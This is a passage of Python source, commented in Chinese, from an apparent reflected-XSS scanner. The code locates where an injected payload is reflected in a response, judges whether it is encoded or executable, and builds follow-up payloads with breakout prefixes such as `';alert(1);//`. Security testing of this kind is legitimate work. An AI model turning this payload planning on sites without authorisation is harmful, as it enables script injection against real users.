      1. 原文精确命中 -> encoding="raw" (可执行与否再看上下文与 breakout);
      2. 归一化解码后命中 -> encoding = 被转义原子的形态 (html-entity / url-encoded / js-escaped
         / mixed 混用), 一律 executable=False;
      3. marker 通配定位 (payload 里的 marker 区被服务端改写/剥离时有意义) -> raw + marker_used;
      4. 部分连续命中 (>= 75% 且 >= 6 字符) -> encoding="mixed", executable=False, 只是"疑似反射";
      5. 都没有 -> found=False, context=None, encoding="absent"。

    注意: context 一律按**原始正文**该偏移左侧的结构判定 (实体化/URL 编码的反射也一样给出
    它在文档里的位置), 因此 context 与 executable 是两个正交结论 —— 例如
    context="js-string-single" + encoding="html-entity" 是"落在 JS 串里的惰性文本"。
    """
    if not isinstance(body, str) or not isinstance(payload, str) or not payload:
        return _absent("正文为空 / 没有给出 payload")

    raw_hits = _occurrences(body, payload)
    if raw_hits:
        index, placement, escaped, reason = _best_raw(body, payload, raw_hits)
        evidence = _evidence(found=True, hits=len(raw_hits), index=index, placement=placement,
                             encoding="raw", executable=escaped, reason=reason)
        notes = (f"原文命中 {len(raw_hits)} 处, 取 offset {index} (优先取可利用 / 更直接的落点)",) + placement.notes
        return _make(found=True, context=placement.context, encoding="raw", executable=escaped,
                     break_out_of=placement.break_out_of, suggestions=_suggestions(placement),
                     evidence=evidence, index=index, encoded_index=index, attribute=placement.attribute,
                     attribute_executable=placement.attribute_executable,
                     reflection=_snippet(body, index, len(payload)), coverage=1.0,
                     tag=placement.tag, notes=notes)

    decoded = _canonicalize(body)
    canon_hits = _occurrences(decoded.text, payload)
    if canon_hits:
        encoded_index = canon_hits[0]
        index, _form = decoded.raw_anchor(encoded_index)
        encoding = _encoding_of(decoded.forms(encoded_index, encoded_index + len(payload)), complete=True)
        placement = _place(body, index, payload)
        reason = "被服务端转义/编码后是惰性文本, 浏览器不会执行" if encoding != "raw" else "解码后才匹配到"
        evidence = _evidence(found=True, hits=len(canon_hits), index=index, placement=placement,
                             encoding=encoding, executable=False, reason=reason,
                             extra="原文里没有完整出现, 只在解码后的正文里匹配到")
        notes = (f"解码后命中 {len(canon_hits)} 处", "原始正文里没有完整 payload") + placement.notes
        return _make(found=True, context=placement.context, encoding=encoding, executable=False,
                     break_out_of=placement.break_out_of, suggestions=_suggestions(placement),
                     evidence=evidence, index=index, encoded_index=encoded_index,
                     attribute=placement.attribute, attribute_executable=placement.attribute_executable,
                     reflection=_snippet(body, index, max(len(payload) * 2, 1)), decoded_only=True,
                     coverage=1.0, tag=placement.tag, notes=notes)

    if marker and marker in payload:
        hit = _marker_hit(body, payload, marker)
        if hit is not None:
            return hit

    size, payload_at, text_at = _coverage(decoded.text, payload)
    ratio = size / len(payload)
    if size >= _PARTIAL_MIN_CHARS and ratio >= _PARTIAL_MIN_RATIO:
        index, _form = decoded.raw_anchor(text_at)
        placement = _place(body, index, payload)
        evidence = _evidence(found=True, hits=1, index=index, placement=placement, encoding="mixed",
                             executable=False,
                             reason="没有完整反射, 只是部分片段连续命中, 判定为不可利用",
                             extra=f"payload[{payload_at}:{payload_at + size}] 连续命中 {size}/{len(payload)} 字符 "
                                   f"({ratio:.0%}), 建议用更精确的对照响应确认")
        notes = (f"部分命中 {size}/{len(payload)} 字符 (未达完整反射)", "编码/截断情况需人工复核") + placement.notes
        return _make(found=True, context=placement.context, encoding="mixed", executable=False,
                     break_out_of=placement.break_out_of, suggestions=_suggestions(placement),
                     evidence=evidence, index=index, encoded_index=text_at, attribute=placement.attribute,
                     attribute_executable=placement.attribute_executable,
                     reflection=_snippet(body, index, max(size, 1)), decoded_only=True,
                     coverage=ratio, tag=placement.tag, notes=notes)

    return _absent(f"最长连续命中只有 {size} 字符 (不足 {_PARTIAL_MIN_CHARS} 字符或占比 < {_PARTIAL_MIN_RATIO:.0%})")


def _marker_hit(body: str, payload: str, marker: str) -> Reflection | None:
    """payload 里的 marker 区被服务端改写 (随机 token 被替换 / 剥离) 时, 用前后缀通配定位。"""
    prefix, _sep, suffix = payload.partition(marker)
    if len(prefix) < 2 and len(suffix) < 2:
        return None
    pattern = re.compile(re.escape(prefix) + r"[\s\S]{0,128}?" + re.escape(suffix))
    match = pattern.search(body)
    if match is None:
        return None
    index = match.start()
    placement = _place(body, index, payload)
    escaped, reason = _breakout(placement, payload)
    observed = _snippet(body, index, match.end() - match.start())
    evidence = _evidence(found=True, hits=1, index=index, placement=placement, encoding="raw",
                         executable=escaped, reason=reason,
                         extra=f"marker '{marker}' 区被服务端改写 / 剥离, 已按前后缀通配定位")
    notes = (f"marker 辅助定位: 观测片段 {observed}",) + placement.notes
    return _make(found=True, context=placement.context, encoding="raw", executable=escaped,
                 break_out_of=placement.break_out_of, suggestions=_suggestions(placement),
                 evidence=evidence, index=index, encoded_index=index, attribute=placement.attribute,
                 attribute_executable=placement.attribute_executable, reflection=observed,
                 coverage=1.0, tag=placement.tag, marker_used=True, notes=notes)


def payload_plan(reflection: Reflection) -> list[str]:
    """把 Reflection 变成"下一步可以直接发"的完整 payload 列表。

    语义 (按可利用性分层, 避免把惰性反射当成"再试一次就通了"):
      - encoding != "raw" (html-entity / url-encoded / js-escaped / mixed / absent):
        返回 []。这类反射在这一处是死文本, 给候选只会制造假希望; 要继续打就换注入点或
        换能绕编码的字符, 不属于"这个落点"的 payload 计划。
      - context 为 None / "none": 返回 [] (落点都没定位到, 拼出来的闭合前缀必然是错的)。
      - encoding == "raw": 返回 suggestions, 并在需要闭合时把 break_out_of 拼到前面
        (suggestions 里已经自带闭合前缀的保持原样, 去重保序)。executable=False 但
        break_out_of 非空时给出的正是"闭合后重试"的完整形态, 例如 js-string-single 的
        `';alert(1);//`; html-text 这种不需要闭合的上下文则原样返回可执行标签。
    """
    if not reflection.found or reflection.encoding != "raw" or not reflection.suggestions:
        return []
    if reflection.context in (None, "none"):
        return []
    prefix = reflection.break_out_of
    plan: list[str] = []
    for item in reflection.suggestions:
        candidate = item if (not prefix or item.startswith(prefix)) else prefix + item
        if candidate not in plan:
            plan.append(candidate)
    return plan
